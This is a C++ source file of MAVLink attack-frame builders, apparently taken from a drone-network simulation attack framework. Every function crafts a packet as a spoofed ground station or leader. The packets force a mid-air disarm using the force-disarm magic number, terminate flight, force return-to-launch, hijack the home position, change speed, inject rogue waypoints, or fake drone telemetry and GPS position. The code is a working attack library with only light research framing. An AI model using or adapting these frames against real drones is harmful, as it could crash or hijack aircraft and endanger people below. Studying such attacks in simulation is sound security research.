// mitm_attacks.cc
// The MAVLink frame builders declared in mitm_attacks.h. Lifted from UAVLnQ's Attacks/attacks.cc, with the
// only change being the time source: the originals used ns-3's Simulator clock, which would drag ns-3 into
// this file, so here time_boot_ms comes from a plain monotonic clock instead.
#include "mitm_attacks.h"

#include <chrono>
#include <cmath>

#include <common/mavlink.h>

// Milliseconds since this program started, for the time_boot_ms / time_usec fields (no ns-3 needed).
static uint32_t BootMs()
{
    static auto start = std::chrono::steady_clock::now();
    auto now = std::chrono::steady_clock::now();
    return static_cast<uint32_t>(std::chrono::duration_cast<std::chrono::milliseconds>(now - start).count());
}

std::vector<uint8_t> CreateHeartbeatPacket(uint8_t system_id)
{
    mavlink_message_t msg;
    uint8_t component_id = 0;  // the autopilot

    mavlink_heartbeat_t heartbeat = {};
    heartbeat.type = MAV_TYPE_QUADROTOR;
    heartbeat.autopilot = MAV_AUTOPILOT_ARDUPILOTMEGA;
    heartbeat.base_mode = 0;
    heartbeat.custom_mode = 0;
    heartbeat.system_status = MAV_STATE_ACTIVE;

    mavlink_msg_heartbeat_encode(system_id, component_id, &msg, &heartbeat);

    uint8_t buffer[MAVLINK_MAX_PACKET_LEN];
    uint16_t len = mavlink_msg_to_send_buffer(buffer, &msg);
    return std::vector<uint8_t>(buffer, buffer + len);
}

std::vector<uint8_t> CreateQgcLocationSpoofPacket(uint8_t system_id, double lat, double lon, double alt)
{
    mavlink_message_t msg;
    uint8_t component_id = 0;  // the autopilot

    mavlink_global_position_int_t global_pos = {};
    global_pos.time_boot_ms = BootMs();
    global_pos.lat = static_cast<int32_t>(lat * 1e7);   // degrees * 1e7
    global_pos.lon = static_cast<int32_t>(lon * 1e7);   // degrees * 1e7
    global_pos.alt = static_cast<int32_t>(alt * 1000);  // millimetres
    global_pos.relative_alt = static_cast<int32_t>(alt * 1000);
    global_pos.vx = 0;
    global_pos.vy = 0;
    global_pos.vz = 0;
    global_pos.hdg = 0;

    mavlink_msg_global_position_int_encode(system_id, component_id, &msg, &global_pos);

    uint8_t buffer[MAVLINK_MAX_PACKET_LEN];
    uint16_t len = mavlink_msg_to_send_buffer(buffer, &msg);
    return std::vector<uint8_t>(buffer, buffer + len);
}

// A forced disarm: COMMAND_LONG with the force-disarm magic number, so the target cuts its motors mid-air.
std::vector<uint8_t> CreateForcedDisarmPacket(uint8_t target_system)
{
    mavlink_message_t msg;
    uint8_t system_id = 255;   // attacker (spoofed GCS)
    uint8_t component_id = 0;

    mavlink_command_long_t cmd = {};
    cmd.target_system = target_system;
    cmd.target_component = 0;                    // the autopilot
    cmd.command = MAV_CMD_COMPONENT_ARM_DISARM;
    cmd.confirmation = 0;
    cmd.param1 = 0.0;                            // 0 = disarm
    cmd.param2 = 21196;                          // force-disarm magic number, so it disarms even while flying
    cmd.param3 = 0;
    cmd.param4 = 0;
    cmd.param5 = 0;
    cmd.param6 = 0;
    cmd.param7 = 0;

    mavlink_msg_command_long_encode(system_id, component_id, &msg, &cmd);

    uint8_t buffer[MAVLINK_MAX_PACKET_LEN];
    uint16_t len = mavlink_msg_to_send_buffer(buffer, &msg);
    return std::vector<uint8_t>(buffer, buffer + len);
}

// Flight termination: COMMAND_LONG that tells the target to end its flight outright.
std::vector<uint8_t> CreateFlightTerminationPacket(uint8_t target_system)
{
    mavlink_message_t msg;
    uint8_t system_id = 255;   // attacker (spoofed GCS)
    uint8_t component_id = 0;

    mavlink_command_long_t cmd = {};
    cmd.target_system = target_system;
    cmd.target_component = 0;
    cmd.command = MAV_CMD_DO_FLIGHTTERMINATION;
    cmd.confirmation = 0;
    cmd.param1 = 1.0;                            // 1 = terminate
    cmd.param2 = 0;
    cmd.param3 = 0;
    cmd.param4 = 0;
    cmd.param5 = 0;
    cmd.param6 = 0;
    cmd.param7 = 0;

    mavlink_msg_command_long_encode(system_id, component_id, &msg, &cmd);

    uint8_t buffer[MAVLINK_MAX_PACKET_LEN];
    uint16_t len = mavlink_msg_to_send_buffer(buffer, &msg);
    return std::vector<uint8_t>(buffer, buffer + len);
}

// Force RTL: SET_MODE into mode 6 (return-to-launch), so the target breaks off and flies home.
std::vector<uint8_t> CreateForcedReturnHomePacket(uint8_t target_system)
{
    mavlink_message_t msg;
    uint8_t system_id = 255;   // attacker (spoofed GCS)
    uint8_t component_id = 0;

    mavlink_set_mode_t set_mode = {};
    set_mode.target_system = target_system;
    set_mode.base_mode = MAV_MODE_FLAG_CUSTOM_MODE_ENABLED;
    set_mode.custom_mode = 6;                    // RTL in ArduCopter

    mavlink_msg_set_mode_encode(system_id, component_id, &msg, &set_mode);

    uint8_t buffer[MAVLINK_MAX_PACKET_LEN];
    uint16_t len = mavlink_msg_to_send_buffer(buffer, &msg);
    return std::vector<uint8_t>(buffer, buffer + len);
}

// Home-position hijack: COMMAND_LONG DO_SET_HOME pointing the target's home at the attacker's spot, so a later
// RTL brings it to the wrong place. lat/lon in degrees, alt in metres AMSL.
std::vector<uint8_t> CreateSetHomePositionPacket(uint8_t target_system, double lat, double lon, double alt)
{
    mavlink_message_t msg;
    uint8_t system_id = 255;   // attacker (spoofed GCS)
    uint8_t component_id = 0;

    mavlink_command_long_t cmd = {};
    cmd.target_system = target_system;
    cmd.target_component = 0;
    cmd.command = MAV_CMD_DO_SET_HOME;
    cmd.confirmation = 0;
    cmd.param1 = 0.0f;                           // 0 = use the location in param5-7
    cmd.param2 = 0.0f;
    cmd.param3 = 0.0f;
    cmd.param4 = 0.0f;
    cmd.param5 = static_cast<float>(lat);
    cmd.param6 = static_cast<float>(lon);
    cmd.param7 = static_cast<float>(alt);

    mavlink_msg_command_long_encode(system_id, component_id, &msg, &cmd);

    uint8_t buffer[MAVLINK_MAX_PACKET_LEN];
    uint16_t len = mavlink_msg_to_send_buffer(buffer, &msg);
    return std::vector<uint8_t>(buffer, buffer + len);
}

// Speed manipulation: COMMAND_LONG DO_CHANGE_SPEED. speedType 0 = airspeed, 1 = groundspeed; speed in m/s.
std::vector<uint8_t> CreateChangeSpeedPacket(uint8_t target_system, float speedType, float speed)
{
    mavlink_message_t msg;
    uint8_t system_id = 255;   // attacker (spoofed GCS)
    uint8_t component_id = 0;

    mavlink_command_long_t cmd = {};
    cmd.target_system = target_system;
    cmd.target_component = 0;
    cmd.command = MAV_CMD_DO_CHANGE_SPEED;
    cmd.confirmation = 0;
    cmd.param1 = speedType;
    cmd.param2 = speed;
    cmd.param3 = 0;
    cmd.param4 = 0;
    cmd.param5 = 0;
    cmd.param6 = 0;
    cmd.param7 = 0;

    mavlink_msg_command_long_encode(system_id, component_id, &msg, &cmd);

    uint8_t buffer[MAVLINK_MAX_PACKET_LEN];
    uint16_t len = mavlink_msg_to_send_buffer(buffer, &msg);
    return std::vector<uint8_t>(buffer, buffer + len);
}

// Mission injection: a MISSION_ITEM spoofed as the leader (sysid 1), to push a rogue waypoint at the target.
// lat/lon in degrees, alt in metres relative.
std::vector<uint8_t> CreateMavlinkMissionPacket(uint8_t target_system, uint8_t target_component,
                                                float lat, float lon, float alt)
{
    mavlink_message_t msg;
    uint8_t system_id = 1;     // spoof the leader (sysid 1) as the source of the mission item
    uint8_t component_id = 1;

    mavlink_mission_item_t mission_item = {};
    mission_item.target_system = target_system;
    mission_item.target_component = target_component;
    mission_item.seq = 0;
    mission_item.frame = MAV_FRAME_GLOBAL_RELATIVE_ALT;
    mission_item.command = MAV_CMD_NAV_WAYPOINT;
    mission_item.current = 0;
    mission_item.autocontinue = 1;
    mission_item.param1 = 0;                     // hold time (s)
    mission_item.param2 = 0;                     // acceptance radius (m)
    mission_item.param3 = 0;                     // pass through waypoint
    mission_item.param4 = 0;                     // yaw angle
    mission_item.x = lat;
    mission_item.y = lon;
    mission_item.z = alt;

    mavlink_msg_mission_item_encode(system_id, component_id, &msg, &mission_item);

    uint8_t buffer[MAVLINK_MAX_PACKET_LEN];
    uint16_t len = mavlink_msg_to_send_buffer(buffer, &msg);
    return std::vector<uint8_t>(buffer, buffer + len);
}

std::vector<std::vector<uint8_t>> CreateComprehensiveSpoofedDronePackets(uint8_t system_id, double lat, double lon,
                                                                         double alt_m)
{
    std::vector<std::vector<uint8_t>> packets;
    packets.reserve(4);

    const uint32_t time_boot_ms = BootMs();
    const uint64_t time_usec = static_cast<uint64_t>(time_boot_ms) * 1000ULL;

    // HEARTBEAT
    {
        mavlink_message_t msg{};
        mavlink_heartbeat_t hb{};
        hb.type = MAV_TYPE_QUADROTOR;
        hb.autopilot = MAV_AUTOPILOT_ARDUPILOTMEGA;
        hb.base_mode = 0;
        hb.custom_mode = 0;
        hb.system_status = MAV_STATE_ACTIVE;

        mavlink_msg_heartbeat_encode(system_id, /*compid*/ 1, &msg, &hb);
        uint8_t buf[MAVLINK_MAX_PACKET_LEN];
        const uint16_t len = mavlink_msg_to_send_buffer(buf, &msg);
        packets.emplace_back(buf, buf + len);
    }

    // SYS_STATUS (a healthy-looking 80% battery, so the ghost reads as a normal drone)
    {
        mavlink_message_t msg{};
        mavlink_sys_status_t st{};
        st.onboard_control_sensors_present = 0;
        st.onboard_control_sensors_enabled = 0;
        st.onboard_control_sensors_health = 0;
        st.load = 500;               // 50.0%
        st.voltage_battery = 16800;  // 16.8 V (mV)
        st.current_battery = 10000;  // 10 A (cA)
        st.battery_remaining = 80;   // 80%
        st.drop_rate_comm = 0;
        st.errors_comm = 0;
        st.errors_count1 = 0;
        st.errors_count2 = 0;
        st.errors_count3 = 0;
        st.errors_count4 = 0;

        mavlink_msg_sys_status_encode(system_id, /*compid*/ 1, &msg, &st);
        uint8_t buf[MAVLINK_MAX_PACKET_LEN];
        const uint16_t len = mavlink_msg_to_send_buffer(buf, &msg);
        packets.emplace_back(buf, buf + len);
    }

    const int32_t lat_e7 = static_cast<int32_t>(std::llround(lat * 1e7));
    const int32_t lon_e7 = static_cast<int32_t>(std::llround(lon * 1e7));
    const int32_t alt_mm = static_cast<int32_t>(std::llround(alt_m * 1000.0));

    // GPS_RAW_INT
    {
        mavlink_message_t msg{};
        mavlink_gps_raw_int_t gps{};
        gps.time_usec = time_usec;
        gps.fix_type = 3;  // 3D fix
        gps.lat = lat_e7;
        gps.lon = lon_e7;
        gps.alt = alt_mm;
        gps.eph = 100;
        gps.epv = 150;
        gps.vel = 0;
        gps.cog = 0;
        gps.satellites_visible = 12;

        mavlink_msg_gps_raw_int_encode(system_id, /*compid*/ 1, &msg, &gps);
        uint8_t buf[MAVLINK_MAX_PACKET_LEN];
        const uint16_t len = mavlink_msg_to_send_buffer(buf, &msg);
        packets.emplace_back(buf, buf + len);
    }

    // GLOBAL_POSITION_INT
    {
        mavlink_message_t msg{};
        mavlink_global_position_int_t gp{};
        gp.time_boot_ms = time_boot_ms;
        gp.lat = lat_e7;
        gp.lon = lon_e7;
        gp.alt = alt_mm;
        gp.relative_alt = alt_mm;
        gp.vx = 0;
        gp.vy = 0;
        gp.vz = 0;
        gp.hdg = 0;

        mavlink_msg_global_position_int_encode(system_id, /*compid*/ 1, &msg, &gp);
        uint8_t buf[MAVLINK_MAX_PACKET_LEN];
        const uint16_t len = mavlink_msg_to_send_buffer(buf, &msg);
        packets.emplace_back(buf, buf + len);
    }

    return packets;
}
